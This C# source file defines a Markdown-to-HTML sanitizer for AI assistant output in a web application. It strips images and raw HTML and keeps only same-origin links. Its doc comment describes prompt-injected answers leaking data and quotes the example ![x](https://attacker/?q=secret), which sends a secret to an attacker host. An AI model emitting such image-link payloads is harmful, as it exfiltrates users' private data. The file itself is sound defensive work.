using Ganss.Xss;
using Markdig;

namespace Framework.Web.AI;

/// <summary>
/// Renders assistant Markdown to safe HTML (plan Rule 4.7, output exfiltration defense). Stricter than the email sanitizer:
/// <list type="bullet">
/// <item>raw HTML in the Markdown is not parsed at all;</item>
/// <item>no <c>img</c>, media, form or script tags, so a prompt-injected answer cannot make the browser load a remote URL
/// (the classic <c>![x](https://attacker/?q=secret)</c> leak);</item>
/// <item>links are kept only when they are same-origin application paths (<c>/app/...</c>, <c>/reports/...</c>, <c>/admin/...</c>,
/// <c>/api/ai/files/...</c> and a few core pages); every other link loses its <c>href</c> and is shown as plain text.</item>
/// </list>
/// </summary>
public static class AiMarkdownSanitizer
{
    private static readonly MarkdownPipeline Pipeline = new MarkdownPipelineBuilder().UseAdvancedExtensions().DisableHtml().Build();

    private static readonly string[] AllowedPrefixes = ["/app/", "/reports/", "/admin/", "/api/ai/files/"];
    private static readonly HashSet<string> AllowedExact = new(StringComparer.OrdinalIgnoreCase)
    {
        "/", "/inbox", "/dashboards", "/reports", "/app", "/admin",
    };

    private static readonly string[] AllowedTags =
    [
        "p", "br", "hr", "strong", "b", "em", "i", "del", "code", "pre", "blockquote",
        "ul", "ol", "li", "h1", "h2", "h3", "h4", "h5", "h6",
        "table", "thead", "tbody", "tr", "th", "td", "a", "span", "sup", "sub",
    ];

    private static readonly HtmlSanitizer Sanitizer = Create();

    /// <summary>Markdown → sanitized HTML safe to render as markup.</summary>
    public static string Render(string? markdown)
    {
        if (string.IsNullOrWhiteSpace(markdown)) return "";
        return Sanitizer.Sanitize(Markdown.ToHtml(markdown, Pipeline)) ?? "";
    }

    /// <summary>True for a same-origin application path the assistant may link to.</summary>
    public static bool IsAllowedLink(string? url)
    {
        if (string.IsNullOrWhiteSpace(url)) return false;
        var value = url.Trim();
        if (value.Any(char.IsControl) || value.Contains('\\') || value.StartsWith("//", StringComparison.Ordinal)) return false;
        if (!value.StartsWith('/')) return false; // absolute URLs, mailto:, javascript:, relative paths: all rejected

        var path = value.Split('?', '#')[0];
        if (path.Contains("/../", StringComparison.Ordinal) || path.EndsWith("/..", StringComparison.Ordinal)) return false;
        return AllowedExact.Contains(path) || AllowedPrefixes.Any(p => path.StartsWith(p, StringComparison.OrdinalIgnoreCase));
    }

    private static HtmlSanitizer Create()
    {
        var sanitizer = new HtmlSanitizer();
        sanitizer.AllowedTags.Clear();
        foreach (var tag in AllowedTags) sanitizer.AllowedTags.Add(tag);
        sanitizer.AllowedAttributes.Clear();
        sanitizer.AllowedAttributes.Add("href");
        sanitizer.AllowedAttributes.Add("align");
        sanitizer.AllowedAttributes.Add("colspan");
        sanitizer.AllowedAttributes.Add("rowspan");
        // Default schemes stay allowed for the library's own pass so same-origin relative paths survive it;
        // the FilterUrl handler below then rejects everything that is not an approved application path.
        sanitizer.AllowedCssProperties.Clear();
        sanitizer.AllowedClasses.Clear();
        sanitizer.AllowDataAttributes = false;
        // Any href that is not an approved same-origin path is dropped (the link text stays).
        sanitizer.FilterUrl += (_, e) =>
        {
            if (!IsAllowedLink(e.OriginalUrl)) e.SanitizedUrl = null;
        };
        return sanitizer;
    }
}
